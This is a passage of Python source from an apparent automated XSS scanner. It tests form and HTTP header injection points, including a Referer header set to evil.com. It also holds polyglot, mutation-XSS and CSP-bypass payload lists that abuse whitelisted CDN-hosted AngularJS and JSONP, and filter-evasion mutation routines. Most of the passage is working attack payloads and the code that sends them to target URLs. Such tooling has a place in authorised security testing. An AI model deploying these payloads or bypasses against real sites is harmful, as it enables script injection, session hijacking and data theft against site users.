                                                          timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp2:
                                        body2 = await resp2.text(errors='replace')

                                if self._payload_reflected(body2, payload):
                                    confidence = self._calculate_confidence(body2, payload, context)
                                    if confidence >= 0.5:
                                        results.append(XSSResult(
                                            url=action_url,
                                            parameter=field_name,
                                            vulnerable=True,
                                            xss_type="reflected",
                                            context=context,
                                            payload_used=payload,
                                            evidence=self._extract_evidence(body2, payload),
                                            confidence=confidence,
                                            injection_point="post",
                                            waf_bypassed=waf_name or "",
                                            severity="high",
                                        ))
                                        break
                            except Exception as _exc:
                                logger.debug(f"Suppressed Exception: {_exc}")
                                continue

                except Exception as e:
                    logger.debug(f"[XSS] Form test failed: {e}")

        return results

    # ──────────────────────────────────────────────────────────
    # Header-based XSS
    # ──────────────────────────────────────────────────────────

    async def scan_headers(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[XSSResult]:
        """Test for XSS via HTTP headers (Referer, User-Agent, etc.)."""
        results = []
        probe = _make_probe()

        headers_to_test = {
            'Referer': f'https://evil.com/{probe}',
            'User-Agent': f'Mozilla/5.0 {probe}',
            'X-Forwarded-For': probe,
            'X-Forwarded-Host': probe,
        }

        for header_name, header_value in headers_to_test.items():
            try:
                hdrs = {header_name: header_value}
                async with session.get(url, headers=hdrs, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    body = await resp.text(errors='replace')

                if probe in body:
                    # Header value reflects — try XSS payload
                    context = self._detect_context(body, probe)
                    payload = '"><img src=x onerror=alert(1)>'
                    hdrs2 = {header_name: header_value.replace(probe, payload)}
                    
                    async with session.get(url, headers=hdrs2, ssl=False,
                                          timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp2:
                        body2 = await resp2.text(errors='replace')

                    if self._payload_reflected(body2, payload):
                        confidence = self._calculate_confidence(body2, payload, context)
                        if confidence >= 0.5:
                            results.append(XSSResult(
                                url=url,
                                parameter=header_name,
                                vulnerable=True,
                                xss_type="reflected",
                                context=context,
                                payload_used=payload,
                                evidence=self._extract_evidence(body2, payload),
                                confidence=confidence,
                                injection_point="header",
                                severity="medium",
                            ))

            except Exception as e:
                logger.debug(f"[XSS] Header test error ({header_name}): {e}")

        return results

    # ──────────────────────────────────────────────────────────
    # v7.4: Polyglot Generator
    # ──────────────────────────────────────────────────────────

    _POLYGLOT_TEMPLATES = [
        # Multi-context escape: breaks out of tag, attr, js string, and comment simultaneously
        '">\'--></style></script><svg/onload={canary}//>',
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror={canary} )///>",
        "<svg%20onload={canary}//",
        "'\"--></title></textarea></script><svg/onload={canary}//>",
        "-->'\"--></style></script><details open ontoggle={canary}//>",
        "{{constructor.constructor('{canary}')()}}",
        "</ScRiPt><ImG sRc=x OnErRoR={canary}//>",
        '<math><mtext></table><mglyph><svg xmlns="http://www.w3.org/2000/svg"><mtext><textarea><path id="</textarea><img onerror={canary} src=1>">',
    ]

    # mXSS payloads — mutation-based XSS (exploits browser HTML parser quirks)
    _MXSS_PAYLOADS = [
        '<svg><![CDATA[><image>]]><title>]&gt;</title><a id="</a><a href="javascript:{canary}">xx</a>',
        '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror={canary}>//">',
        '<form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id="</textarea><img onerror={canary} src=1>">',
        '<svg><desc><noscript><style></desc></noscript></svg><img src=1 onerror={canary}>',
        '<svg><foreignObject><p><style>/*</style><p title="*/</p><img src=x onerror={canary}>">',
    ]

    # CSP bypass techniques
    _CSP_BYPASSES = {
        "unsafe-inline": [
            '<script>{canary}</script>',
            '<svg onload={canary}>',
        ],
        "unsafe-eval": [
            '<img src onerror="eval(atob(\'cHJpbnQoMSk=\'))">',
        ],
        "nonce": [
            # If we can find a nonce in the page
            '<script nonce="{nonce}">{canary}</script>',
        ],
        "*.googleapis.com": [
            '<script src="https://accounts.google.com/o/oauth2/revoke?callback={canary}"></script>',
        ],
        "*.cloudflare.com": [
            '<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>'
            '<div ng-app>{{"".constructor.constructor(\'alert(1)\')()}}',
        ],
        "*.jsdelivr.net": [
            '<script src="https://cdn.jsdelivr.net/npm/angular@1.6.0/angular.min.js"></script>'
            '<div ng-app>{{"".constructor.constructor(\'alert(1)\')()}}',
        ],
    }

    def _generate_polyglots(self, canary: str = "print(1)") -> List[str]:
        """Generate dynamic polyglot payloads with the given canary."""
        payloads = []
        for tmpl in self._POLYGLOT_TEMPLATES:
            payloads.append(tmpl.replace("{canary}", canary))
        return payloads

    def _generate_mxss_payloads(self, canary: str = "print(1)") -> List[str]:
        """Generate mutation-XSS payloads."""
        payloads = []
        for tmpl in self._MXSS_PAYLOADS:
            payloads.append(tmpl.replace("{canary}", canary))
        return payloads

    async def _analyze_csp(self, url: str, session: aiohttp.ClientSession) -> Dict[str, any]:
        """Analyze Content-Security-Policy headers for bypass opportunities.

        Returns:
            Dict with keys: has_csp, directives, bypasses, nonce
        """
        result = {"has_csp": False, "directives": {}, "bypasses": [], "nonce": ""}

        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                csp_header = resp.headers.get("Content-Security-Policy", "")
                body = await resp.text(errors='replace')
        except Exception:
            return result

        if not csp_header:
            return result

        result["has_csp"] = True

        # Parse CSP directives
        for directive in csp_header.split(";"):
            directive = directive.strip()
            if not directive:
                continue
            parts = directive.split()
            if parts:
                key = parts[0].lower()
                values = parts[1:] if len(parts) > 1 else []
                result["directives"][key] = values

        # Check for bypass opportunities
        script_src = result["directives"].get("script-src", [])
        default_src = result["directives"].get("default-src", [])
        sources = script_src or default_src

        for src in sources:
            src_lower = src.lower().strip("'")
            if src_lower in self._CSP_BYPASSES:
                result["bypasses"].extend(self._CSP_BYPASSES[src_lower])
            # Check for whitelisted CDNs
            for cdn_pattern, bypass_payloads in self._CSP_BYPASSES.items():
                if cdn_pattern.startswith("*") and cdn_pattern[1:] in src_lower:
                    result["bypasses"].extend(bypass_payloads)

        # Extract nonce if present
        nonce_match = re.search(r"'nonce-([^']+)'", csp_header)
        if nonce_match:
            result["nonce"] = nonce_match.group(1)

        # Also try to find nonce in page HTML
        if not result["nonce"]:
            html_nonce = re.search(r'<script[^>]+nonce=["\']([^"\']+)', body)
            if html_nonce:
                result["nonce"] = html_nonce.group(1)

        if result["nonce"]:
            for i, bp in enumerate(result["bypasses"]):
                result["bypasses"][i] = bp.replace("{nonce}", result["nonce"])

        return result

    def _mutate_payload(self, payload: str) -> List[str]:
        """Generate mutations of a payload to bypass filters.

        Applies encoding, case randomization, and structural modifications.
        """
        mutations = []

        # Case randomization
        case_rand = ""
        for ch in payload:
            if ch.isalpha() and random.random() > 0.5:
                case_rand += ch.upper() if ch.islower() else ch.lower()
            else:
                case_rand += ch
        if case_rand != payload:
            mutations.append(case_rand)

        # Double URL encoding
        mutations.append(quote(quote(payload)))

        # HTML entity encoding of key chars
        entity_map = {'<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#x27;', '/': '&#x2F;'}
        # Partial encoding — only encode some chars
        partial = payload
        for ch, ent in entity_map.items():
            if ch in partial and random.random() > 0.5:
                partial = partial.replace(ch, ent, 1)
        if partial != payload:
            mutations.append(partial)

        # Unicode normalization bypass
        unicode_map = {'<': '\\u003c', '>': '\\u003e', '"': '\\u0022', "'": '\\u0027'}
        uni_payload = payload
        for ch, uni in unicode_map.items():
            uni_payload = uni_payload.replace(ch, uni)
        if uni_payload != payload:
            mutations.append(uni_payload)

        # Null byte injection
        mutations.append(payload.replace('<', '<%00'))

        # Tab/newline insertion in tag names
        if '<svg' in payload.lower():
            mutations.append(payload.replace('<svg', '<svg\t'))
            mutations.append(payload.replace('<svg', '<svg\n'))
        if '<img' in payload.lower():
            mutations.append(payload.replace('<img', '<img\t'))

        return mutations[:6]  # Cap at 6 mutations

    # ──────────────────────────────────────────────────────────
    # Utility
    # ──────────────────────────────────────────────────────────

    def _inject_param(self, url: str, param: str, params: Dict, value: str) -> str:
        """Build URL with modified parameter value."""
        parsed = urlparse(url)
        new_params = {}
        for k, v in params.items():
            if k == param:
                new_params[k] = value
            else:
                new_params[k] = v[0] if isinstance(v, list) else v
        new_query = urlencode(new_params, doseq=False)
        return urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                          parsed.params, new_query, parsed.fragment))
